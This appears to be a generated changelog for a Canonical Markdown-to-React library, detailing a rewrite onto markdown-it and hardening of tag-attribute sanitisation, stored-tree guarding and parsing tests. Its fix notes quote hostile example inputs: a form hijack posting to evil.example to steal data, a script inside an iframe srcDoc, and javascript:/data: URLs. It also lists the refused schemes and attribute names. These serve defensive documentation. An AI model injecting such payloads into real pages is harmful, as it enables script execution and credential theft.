# Change Log

All notable changes to this project will be documented in this file.
See [Conventional Commits](https://conventionalcommits.org) for commit guidelines.

# [0.54.0](https://github.com/canonical/pragma-web/compare/v0.53.0...v0.54.0) (2026-12-22)

**Note:** Version bump only for package @canonical/markdown-react





# [0.53.0](https://github.com/canonical/pragma-web/compare/v0.53.0-experimental.0...v0.53.0) (2026-12-20)

**Note:** Version bump only for package @canonical/markdown-react





# [0.53.0-experimental.0](https://github.com/canonical/pragma-web/compare/v0.52.0...v0.53.0-experimental.0) (2026-12-20)

**Note:** Version bump only for package @canonical/markdown-react





# [0.52.0](https://github.com/canonical/pragma-web/compare/v0.51.0...v0.52.0) (2026-12-17)

### Bug Fixes

* **monorepo:** stops publishing source maps without their sources ([#1643](https://github.com/canonical/pragma-web/issues/1643)) ([247664f](https://github.com/canonical/pragma-web/commit/247664f57cc2564d278b3ea8e9330c69b21dfa67))


# [0.51.0](https://github.com/canonical/pragma-web/compare/v0.50.0...v0.51.0) (2026-12-06)

* feat(markdown-core)!: reads Markdown into a guarded tree that React draws, with tags for untrusted text (#1497), closes [#1497](https://github.com/canonical/pragma-web/issues/1497)

### BREAKING CHANGES

* @canonical/react-markdown is now @canonical/markdown-react.
  readMarkdown, extractHeadings, remarkPreset and rehypePreset, and the Heading,
  HeadingDepth, MarkdownTreeData, MarkdownError, ReadMarkdownOptions and
  ReadMarkdownResult types, are imported from @canonical/markdown-core.

  * refactor(markdown-core): reads without a Markdown serialiser or a unified processor

  remark-gfm registers the extensions a Markdown serialiser needs to write
  GitHub-flavoured Markdown as well as the ones that read it, which pulled
  mdast-util-to-markdown and markdown-table into every bundle that reads. The
  GFM preset now registers only the reading halves, micromark-extension-gfm and
  gfmFromMarkdown.

  readMarkdown and extractHeadings now attach the same presets without a
  unified processor and call the parser and the HTML conversion directly, so
  unified, vfile and their helpers leave the reading bundle. The presets are
  still unified plugins, and the MDX preset runs them through unified as before.

  Output is byte-identical on every test document. Minified and gzipped,
  reading alone goes from 145.4 KB (43.6 KB) to 117.9 KB (35.2 KB), and
  Markdown from 175.9 KB (54.0 KB) to 150.4 KB (46.2 KB).

  * feat(markdown-core): reads tags a components map allows, falling back to plain Markdown

  A text may now use tags, <Callout title="Note">, when the reader is given
* aligned table cells render align="…" instead of
  style="text-align:…"; a quote that is not an admonition no longer passes
  other attributes to its <blockquote>, and the default table, code and code
  block no longer forward props other than className and children.

  * fix(ds-app-launchpad): passes a preview heading only its content

  The editor's preview headings spread every prop the Markdown renderer gave
  them onto the heading element. Each heading override now takes its
  children by name and PreviewHeading renders the tag with its content only,
  so no attribute of the document reaches the heading.

  * test(markdown-core): warms the routines up before measuring their growth

  Under a parallel run the quadratic reference measured as linear once: the
  first, smallest size ran before the engine had compiled the routine, which
  flattened the slope. Each routine now runs once at every size before it is
  measured, and the reference passes when any of three measures shows
  quadratic growth, as the scan passes when any shows linear growth, so load
  cannot tip either verdict.

  * test(markdown-core): gives every drawer the plain documents and guarded trees

  Each drawer copied the expected HTML of the plain Markdown fixtures and of
  the tampered trees from the React tests. The testing entry now carries
  markdownDocuments, the plain fixtures with the HTML every element the
  reader produces is drawn as, and each hostile tree's guarded field, the
  tree guardTree returns for it, so a drawer can check its guard step and
  its drawing step against one source. The core checks the guarded trees and
  the error counts; the React package checks the HTML.

  * docs(markdown-react): states the attribute rules, what a stored tree may hold, and how each guarantee is proved

  Both READMEs now give the tag attribute policy next to the tag example:
  the refused names, the dangerous schemes refused in any value, the URL
  attributes and their allowed protocols, what is kept (icon="mdi:home") and
  what is now an error (title="Data: …"), and that a component decides what
  it does with each prop, one that spreads them being trusted with them.

  The guarantees table is re-read against the code: each row names the test
  that proves it, and two rows are added, that no text or tree can make
  reading or drawing throw, and what a stored tree may contain. The
  contradiction about sanitize={false} on MarkdownTree is gone with the prop;
  Markdown's sanitize is documented as deciding only what becomes of raw
  HTML. Override examples name their props instead of spreading them, and
  the package's own components are said never to spread a document's
  attributes. The core README lists the ./draw and ./testing exports, and
  says protocol-relative URLs are kept, as Markdown links keep them.

  * test(markdown-react): shows the drawer sets only allowed properties on an unguarded element

  toReactNode sets on an HTML element only the properties its tag may carry,
  even for a tree that did not pass the guard; a test now draws one directly,
  which also brings the package back to full branch coverage.

  * refactor(markdown-react)!: compiles MDX with a plugin list of its own

  The MDX preset no longer borrows the reader's unified presets. It runs
  remark-gfm, an admonitions plugin of the package's own and rehype-slug with
  the user-content- prefix, the same steps the reader takes, so compiled pages
  keep their markup and heading ids.

  remark-gfm and rehype-slug are optional peer dependencies, beside vite and
  @mdx-js/rollup: an application that compiles MDX installs them, and one that
  never does installs none of them. The core exports ADMONITION_MARKER, the
  marker both readers recognise.

  * feat(markdown-core)!: reads Markdown with markdown-it and rules of its own

  readMarkdown now parses with markdown-it, for CommonMark, tables and
  double-tilde strikethrough, and builds the tree itself, with GFM task list
  items, footnotes, autolink literals and admonitions written here. Tags keep
  every rule they had: capitalised names from the allow-list, quoted or bare
  attributes checked by findTagAttributeProblem, self-closing and paired,
  nested, Markdown inside, block and inline, a paragraph of tags unwrapped,
  every problem reported with its line and column and the text read again as
  plain Markdown. Raw HTML is removed when sanitising and shown as text
  otherwise, as before.

  The trees match those of the micromark pipeline on all 652 CommonMark
  examples, the corpus, the fixtures and both READMEs but one corpus text,
  which the reference reads as an HTML block and hides and markdown-it shows
  as text; the identity test keeps that pipeline as a development dependency
  to prove it. Autolink literals follow the GFM specification, trail and
  parenthesis rules included. Footnotes are read in linear time.

  No scan runs before parsing: the reader reads every slow family measured in
  about linear time. The limits are maxLength (64 KiB, before parsing) and
  maxDepth (128 levels, as markdown-it's nesting limit and then the tree's
  depth). The scan's limits (maxDelimiterRun, maxEmphasisRuns,
  maxBracketDepth, maxQuoteDepth, maxListDepth, maxTagDepth, maxFootnotes,
  maxSetextHeadings, maxBlockquotes) are gone from MarkdownLimits and
  DEFAULT_LIMITS. remarkPreset and rehypePreset are no longer exported. The
  tree's types are declared by the package (MarkdownRoot, MarkdownElement,
  MarkdownText, MarkdownContent, MarkdownProperties), a subset of hast, and
  MarkdownTreeData is MarkdownRoot.

  The dependencies go from 17 direct and 97 installed to two direct
  (markdown-it and github-slugger) and eight installed.

  * refactor(markdown-react)!: draws the tree types the core declares

  toReactNode takes the core's MarkdownRoot and MarkdownContent, so the
  package no longer depends on @types/hast; it stays a development dependency
  for tests that build hast trees by hand.

  * test(markdown-core): measures reading time and growth for every slow family

  Each family a reviewer, a structured fuzz or the former scan found slow (lazy continuation lines, fence tricks, emphasis and link-label runs, repeated list and task items, hard breaks, table rows, footnotes, CRLF headings, unclosed tags, autolink bait) is read at 64 KiB in bounded time, and its growth from 16 to 128 KiB is measured against a quadratic routine the same measure must tell apart.

  * feat(markdown-core): exports a seeded generator of random Markdown from ./testing

  generateMarkdown strings the markers of every construct the reader knows together at random. The core reads 8,000 such texts, with and without tags, sanitised or not, and checks that none throws and that the guard keeps every tree unchanged.

  * test(markdown-react): counts each class of difference between compiled MDX and Markdown

  Over the 652 CommonMark examples and the corpus, 540 texts draw the same compiled as MDX as read as Markdown, MDX refuses 109, and the other 126 differ because MDX is not Markdown: indentation of four columns (52), raw HTML (56), braces and ESM (10), unsafe URLs and attributes (8). The test names the cause of each difference and keeps the counts.

  * docs(markdown-core): describes the markdown-it reader, its GFM, its limits and its dependencies

  The README states what is read by markdown-it and what by the package (single-tilde strikethrough is not supported), every difference from the previous reader, the two limits and what is measured about time (no scan, no worker build condition), and the dependencies.

  * docs(markdown-react): describes the MDX differences, its optional peers and the time guarantee

  The README lists the four classes of difference between compiled MDX and Markdown with their counts, names remark-gfm and rehype-slug as optional peers of the Vite entry, drops the worker build condition, and states each guarantee with the test that proves it.

  * test(markdown-core): bounds reading time against an ordinary document read now

  Under the root gate's parallel load a 64 KiB family took six seconds where it takes a tenth of one idle. The bound is now two seconds or thirty times an ordinary document's reading time, whichever is longer.

  * test(markdown-core): gives each reading-time test a minute under load

  Reading a family at 64 KiB seven times, with the ordinary document it is bounded against, passed its bound but went past Vitest's five-second default under the root gate.

  * fix(markdown-core): ends a quote's paragraph at a footnote definition

  A definition on a lazy continuation line after a quote's paragraph was read as part of that paragraph, so the note was never defined. It now ends the paragraph, as GFM does.

  * fix(markdown-core): never reads a link inside a link

  A footnote reference in a link's text drew a link inside the link, and an autolink in a link's text did too, which a browser splits apart and React then re-renders on the client. A footnote reference now follows the outermost link, keeping its note referenced, and an autolink there is drawn as its text.

  * fix(markdown-core): guards placements through ancestors, shared nodes and tree size

  guardTree checked only an element's parent, so a stored link below a link through emphasis or a superscript passed and broke hydration. ELEMENT_EXCLUSIONS now names what may not sit anywhere below an element, a link or a checkbox below a link, and the guard enforces it through every element and tag.

  It also re-walked shared nodes, taking exponential time on a structured-cloned tree whose nodes repeat. A node object met twice is now refused, and the guard draws at most maxNodes nodes, MAX_TREE_NODES by default: four for each character of the longest text read by default, where the densest text measured makes three.

  ./testing exports generateNesting, random trees of every element the reader produces nested in and out of place, which the React drawer hydrates.

  * fix(markdown-core): draws an input of a stored tree only as a disabled checkbox

  A stored input with no properties drew a live text box, and a checked checkbox without disabled drew one a reader could tick, with a React warning on every render. guardTree now drops an input unless it keeps type="checkbox" and disabled, as the reader draws a task item's.

  * fix(markdown-core): removes an unsafe URL rather than emptying it

  Read unsanitised, an unsafe link kept href="", a working link to the page itself, and an unsafe image source was emptied, which React warns about on every render, while a sanitised reading removed the property and the guard emptied it. The reader in both modes and guardTree now remove the property; a link stays an anchor with its text, as a sanitised reading and GitHub draw it.

  * fix(markdown-core): refuses autoFocus and React's warning switches on tags

  autoFocus takes the page's focus, and suppressHydrationWarning and suppressContentEditableWarning tell React to hide a difference it would report, so a text may no longer pass them to a tag's component. The READMEs also name srcSet, value, defaultValue and defaultChecked as attributes that pass, as examples of why a component should not spread its props.

  * feat(markdown-core): takes a components map as the tag list, without entries that have no component

  readMarkdown's tags and guardTree's tagNames now also take a drawer's components map. An entry whose value is undefined or null names no tag: reading reports it as an unknown tag and the guard refuses it, so every drawer treats such an entry alike.

  * fix(markdown-react): refuses a tag whose components entry is undefined

  Markdown and MarkdownTree pass the components map itself to the core, so a tag whose entry is undefined is an unknown tag when read and dropped when drawn, rather than drawn as a bare element.

  * refactor(markdown-core)!: lists the headings of a tree rather than of a text

  extractHeadings read its text again with no tags and the default limits, so it could not list the headings of a text read with other options. It now takes the tree readMarkdown returned, follows whatever options the text was read with, needs no parser, and is exported from ./draw as well, for a stored tree.
* extractHeadings takes a tree instead of a text: call extractHeadings(readMarkdown(source, options).tree).

  * feat(markdown-core): prefixes every id of a reading with an id prefix

  Every text read with the default ids drew the same footnotes heading id, and the same footnote and heading ids, so two texts on one page collided. readMarkdown's idPrefix option starts every id it writes, and every reference to one, with a prefix of the caller's, and guardTree's idPrefix keeps only ids that start with it. Both default to none, which reads today's ids.

  * feat(markdown-react): passes an id prefix to the reader and the guard

  Markdown and MarkdownTree take an idPrefix prop, so two documents on one page can draw ids that never collide.

  * fix(react-ds-app-launchpad): keeps the preview's footnotes heading for screen readers

  The preview's h2 override drew the hidden Footnotes heading as a visible h3 without its id, so the footnotes named nothing. It now draws that heading as the reader does, and each preview prefixes its ids with its own useId, so two previews share none.

  * fix(markdown-core): reads quotes, tables, definitions, raw HTML, fence info and autolinks as the specifications say

  A differential run against the previous reader and GitHub's cmark-gfm found these, each now read as CommonMark 0.31.2 or GFM says:

  - a line indented as code is not a quote's continuation, even when it starts with >;
  - a table's header line may not open a quote or a list item, and its delimiter row holds a pipe;
  - an empty list item does not end a link reference definition's lines, and a destination ends at its line's end;
  - a last line of spaces with no line ending is kept, so an unclosed fence holds it;
  - raw HTML shown as text keeps an indented opener, and a block left open in a container ends with it;
  - a fence's info string is trimmed of spaces and tabs only, so a no-break space is kept;
  - no URL autolink follows [ or ].

  * fix(markdown-core): ends a definition's lines at a heading's underline

  A lone - under [r]: is a setext underline, so the text is a heading, as CommonMark and GitHub read it, not a definition whose destination is -.

  * feat(markdown-core): lets a caller list extra schemes a Markdown link may use

  readMarkdown, guardTree, Markdown and MarkdownTree take linkSchemes, such as ["ds"], so a link written [Button](ds:Button), as a reference link or as <ds:Button>, keeps its href as written for an a override to draw. Images, other URL attributes, tags and literal autolinks never take them. A name that is not a scheme's, or a scheme that can run code (javascript, vbscript, data, blob, file), throws a TypeError. With none listed, nothing changes.

  * fix(markdown-core): ends a link destination at whitespace, even after a backslash

  markdown-it let a backslash carry a destination over a tab, so [p]:\ followed by a tab and > was read as a definition. A destination now ends at a space, tab, control character or line ending unless it is in angle brackets, where an escaped > still continues it. Line endings are also normalised before parsing, so a lone carriage return reads as a line feed throughout.

  * test(markdown-core): names every class of difference from the previous reader

  A structured generator nests every block and inline construct in every container, with tabs, CRLF and Unicode, and every text read differently from the previous reader is shortened to its smallest form and must match a named class, each saying which reading follows CommonMark or GFM. The reference reader moves to a module the identity test shares.

  * docs(markdown-core): lists every class of difference from the previous reader

  The core README's table of differences now names every class the differential test finds, each with which reading follows CommonMark or GFM, and no longer says one CommonMark example differs: none does. The root README no longer says the package holds shared presets.

  * test(markdown-react): names each difference between MDX and Markdown by what differs in the drawings

  The parity test named a difference by the first pattern its text contained. It now draws each text three ways, through Markdown, as plain Markdown compiled by MDX on micromark, and as MDX, and names the cause where the drawings differ: the reading between the first two, the MDX language between the last two. The README's table lists every cause with its count, single tildes and the parser differences included.

  * feat(markdown-core): writes the corpus's expected HTML canonically, with drawCorpusHtml

  The corpus's expected HTML was written as React's server renderer writes it, an image preload and self-closed void elements included, so every other drawer had to normalise React's quirks. ./testing now exports drawCorpusHtml, which writes a guarded tree as canonical HTML, and every expected HTML of the corpus is its output, checked by a test.

  * test(markdown-react): compares drawn markup with the corpus's canonical HTML once both are parsed

  * refactor(markdown-core): reads tokens and lists with .at() where it costs no time

  The reader read markdown-it's tokens by index with a cast. It now reads them with .at() through readToken, which throws on a token markdown-it did not give, and the locator, the heading walks and the footnotes do the same. Reading 64 KiB families takes no longer, measured side by side. The autolink scans keep indexed reads of their typed arrays, read once a character, where .at() measured ten to eighty times slower; each says so.

  * docs(markdown-core): gives the bundle sizes measured after this round

  * fix(markdown-core): reads definitions and unclosed links in linear time again

  The quote correction scanned the lines after every line markdown-it tried as a quote, even one that was no quote, running the quote's ending rules on each: many definitions took quadratic time. It now scans only after a line that opens a quote. The destination correction scanned to the end of the line at every (; it now lets markdown-it read the destination first and reads it again, shorter, only when it went past a line ending or an escaped space.

  The reading-time test adds the definition, unclosed-link, angle-destination and escaped-destination families, and the input that makes each correction and rule work hardest.

  * feat(markdown-core): strikes text through with single tildes, as GFM says

  GFM 6.5 strikes text through between one or two tildes, and GitHub does: ~one~ was left as text. A small inline rule records a single tilde as a delimiter markdown-it pairs only with another single one, in linear time; runs of three or more stay text.

  * fix(markdown-core): links no e-mail address whose domain starts with a dot

  GFM 6.9 wants every part of an address's domain to hold a character, so a@.c is no address; it was linked as mailto:a@.c.

  * feat(markdown-core): places a tag of a declared kind as the element of its kind

  A tag's component could draw a link inside a link, or a block in a line of text, and the browser then repaired the markup. readMarkdown, guardTree, Markdown and MarkdownTree take tagKinds, beside the components map: a block tag is placed and filled as a quote is, an inline tag as emphasis, an interactive tag as a link, so it never sits below a link or another interactive tag. One out of place is unwrapped, its content kept. An undeclared tag keeps today's placement, and the READMEs say what it must draw.

  * fix(markdown-core): refuses an id prefix that is not a name

  An id prefix with a space or a quote drew ids a browser reads apart, and an aria-describedby whose first reference named a host element. readMarkdown and guardTree now throw a TypeError unless the prefix starts with a letter and holds only letters, digits, _ and -; every id still holds a hyphen after it, so none can shadow a page global.

  * fix(react-ds-app-launchpad): gives each preview an id prefix the reader accepts

  * feat(markdown-core): guards a stored tree with the limits it was read with, and says when one is met

  MarkdownTree cut a tree read with raised limits short at 262,144 nodes or depth 256, silently. guardTree takes limits, from which maxDepth and maxNodes follow, and calls onLimit with the limit met when it refuses anything for one. Markdown and MarkdownTree take limits; MarkdownTree draws nothing for a tree past them, never a tree cut short, and calls its onLimit.

  * test(markdown-core): says a JSON tree, not any tree, cannot make guarding or drawing throw

  * test(markdown-react): names a removed URL only where Markdown lacks the URL MDX keeps

  The parity test called any difference between two elements of one name an unsafe URL, ids, classes and alignment included. It now names a removed URL only where Markdown's element lacks an href or src that MDX's has; other attribute differences are the parsers'. Single tildes no longer differ.

  * fix(markdown-core): ends a table at a lone tag, and reads no heading or fence as its header

  GFM ends a table where another block begins: a line holding only a tag became a row, and a heading or a fence over a delimiter row became a table's header, its marker a cell. A rule run only while a table's body is read ends it at a lone tag, and the header correction also refuses a heading or a fence; each looks at one line.

  * test(markdown-core): names every difference over 10,680 nested documents, with corrected citations

  The differential test adds a generator of nested documents, every block and inline construct in up to three levels of quotes, list items and footnotes, with tabs, CRLF and Unicode, beside the structured one: 2,123 of 10,680 documents read differently from the previous reader, each named. New classes cover emphasis runs, code spans holding a line ending, checks before a line ending, tight lists at a quote's end, nested empty items and unclosed fences in list items; widened patterns cover partial tabs and indented code after any container. The README's table puts the two differences an author may meet first, and its citations are checked against the specifications: a code span over a lazy line follows CommonMark 4.8 here.

  * docs(markdown-core): names the no-break space after a lone tag as a difference markdown-it makes

  * test(markdown-core): covers undeclared tag kinds and an empty element at the depth limit

  * fix(markdown-core): reports tags out of place for their kind, and shared nodes, rather than dropping them silently

  A tag out of place for its declared kind was unwrapped with no error; it is now a reading error with its line and column, and the text is read as plain Markdown, while the guard still unwraps one in a stored tree. A kind that does not exist throws a TypeError. A node object met twice was dropped without a word; guardTree reports it through onLimit as sharedNode, and MarkdownTree then draws nothing, as for the other limits. onLimit is documented as called while rendering: record or log, do not set state.

  * test(markdown-core): measures reading-time growth only on runs without coverage

  Coverage instruments every branch and slows some families more than others under load, which made the growth measure fail once under coverage. vitest's config provides whether --coverage is on, and the growth test is skipped then; the bounded-time checks still run.

  * test(markdown-core): names the last forms outside the classes, and compares carriage returns in text alone

  E-mail domains with an empty part, a table after a list item's table, a partial tab after spaces in a quote and an empty processing instruction now have named classes. The test normalised carriage returns in the reference's JSON, which also changed a literal backslash and r; it now normalises text values only.

  * fix(markdown-core): requires an id prefix to end with a hyphen

  With a prefix that did not end in a hyphen, two documents could draw the same id: prefix x and a heading user content z, or prefix xuser-content- and a heading z. A prefix must now end with -. The README lists the e-mail and list-table differences, and says why a@b-.c stays linked: GFM 6.9 forbids only a last character of - or _.

  * refactor(markdown-core): names each tag kind in errors from a table

  ---------
* guardTree no longer takes sanitize, and MarkdownTree no
  longer takes a sanitize prop: the guard's rules are the same for every
  tree, so the switch had nothing left to change. Markdown keeps sanitize,
  which now only decides whether raw HTML is removed or shown as text.

  * fix(markdown-core): checks every name and value of a tag's attributes

  A tag passed <Button form="login" formAction="https://evil.example/steal">,
  <Iframe srcDoc="<script>…">, is, contentEditable and httpEquiv to its
  component; <Link to="javascript:…"> and <Link url="data:…"> were not
  guarded because the name was not a URL name; only the first candidate of a
  srcSet was checked; and legitimate values were emptied without a word:
  <Icon icon="mdi:home" /> lost its icon.

  A tag's attributes now follow one policy, the same when reading and when
  drawing a stored tree:

  - Refused names: event handlers, style, children, dangerouslySetInnerHTML,
    key, ref, srcDoc, is, form and every form override of a button,
    httpEquiv, contentEditable and the names every object inherits.
  - Any value that starts with javascript:, vbscript:, data:, blob: or file:,
    once stripped of controls and whitespace the way a browser strips a URL,
    is refused whatever the attribute's name.
  - A URL attribute (the HTML URL attributes without icon, with background
    and longdesc, and any name containing href, src, action or base) must hold
    relative URLs or http, https, irc, ircs, mailto or xmpp ones; every
    candidate of a srcSet and every URL of a ping is checked.
  - Nothing is emptied: a refused attribute is an error with its line and
    column, and the text is read as plain Markdown; drawing drops it.

  * test(markdown-core): carries every reviewed input in the shared corpus

  The corpus every drawer renders now holds the inputs the attribute fixes
  answer, with the HTML a drawer must produce: names every object inherits,
  srcDoc, a tag aimed at the host page's form, is, contentEditable,
  httpEquiv, dangerous schemes under names that are not URL names and hidden
  by controls, blob:, file: and vbscript:, an unsafe second srcSet candidate,
  base names and ping lists; and, accepted, an icon name with a colon, values
  with colons, safe srcSet lists and protocol-relative links, with a title
  starting with "Data:" as the refusal it now is.

  A new hostileTrees list carries stored trees that did not come from the
